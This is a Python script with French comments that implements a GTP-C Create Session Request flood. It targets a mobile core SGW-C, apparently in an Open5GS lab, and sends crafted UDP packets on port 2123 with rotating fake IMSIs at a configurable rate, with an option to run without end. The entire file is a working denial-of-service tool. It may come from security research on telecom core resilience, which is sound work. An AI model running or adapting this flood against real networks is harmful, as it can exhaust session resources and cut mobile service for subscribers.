#!/usr/bin/env python3
"""Attaque par inondation de Create Session Request (flood GTP-C), depuis un
noeud attaquant isole. CSR identique a celui qu'Open5GS accepte. Pur Python.
Env : CIBLE (SGW-C, def 172.22.0.5), RATE (CSR/s, def 150), POOL (IMSI, def 1000),
DUREE (s, def 60 ; 0 = sans fin)."""
import os, socket, time

CIBLE = os.getenv("CIBLE", "172.22.0.5")
PORT = 2123
RATE = int(os.getenv("RATE", "150"))
POOL = int(os.getenv("POOL", "1000"))
DUREE = float(os.getenv("DUREE", "60"))

BODY = bytes.fromhex("0100080000010121436587f04b000800534309608937133556000d001800f110000100f11000019b015300030000f11052000100064d000a0000100000000002000000570009008a000000adac160009570009018700000000ac1600074700090008696e7465726e6574800001000063000100014f00050001000000007f0001000048000800000f4240000f42405d001f0049000100055000160061090000000000000000000000000000000000000000720002000000")
IMSI_OFF, TEID_OFF = 4, 72


def tbcd(imsi):
    s = imsi if len(imsi) % 2 == 0 else imsi + 'f'
    o = bytearray()
    for i in range(0, len(s), 2):
        a, b = s[i], s[i + 1]
        o.append((0xf0 | int(a, 16)) if b == 'f' else ((int(b, 16) << 4) | int(a, 16)))
    return bytes(o)


def paquet(imsi, teid, seq):
    body = bytearray(BODY)
    body[IMSI_OFF:IMSI_OFF + 8] = tbcd(imsi)
    body[TEID_OFF:TEID_OFF + 4] = teid.to_bytes(4, 'big')
    ln = 8 + len(body)
    hdr = bytes([0x58, 0x20]) + ln.to_bytes(2, 'big') + (0).to_bytes(4, 'big') + seq.to_bytes(3, 'big') + b'\x00'
    return hdr + bytes(body)


def imsi_for(i):
    return f"0010100{900000+i:08d}"


def main():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    print(f"[attaque] flood CSR -> {CIBLE}:{PORT} | {RATE} CSR/s | pool={POOL} | duree={DUREE or 'sans fin'} s", flush=True)
    t0 = time.time(); seq = 0; envoyes = 0; i = 0
    try:
        while DUREE == 0 or time.time() - t0 < DUREE:
            debut = time.time()
            for _ in range(RATE):
                i = i % POOL + 1
                seq = (seq + 1) & 0xFFFFFF
                try:
                    s.sendto(paquet(imsi_for(i), 0x200000 + i, seq), (CIBLE, PORT)); envoyes += 1
                except Exception:
                    pass
            print(f"[attaque] {envoyes} CSR envoyes ({int(time.time()-t0)} s)", flush=True)
            dt = time.time() - debut
            if dt < 1.0:
                time.sleep(1.0 - dt)
    except KeyboardInterrupt:
        pass
    print(f"[attaque] termine : {envoyes} CSR envoyes au total.", flush=True)


if __name__ == "__main__":
    main()
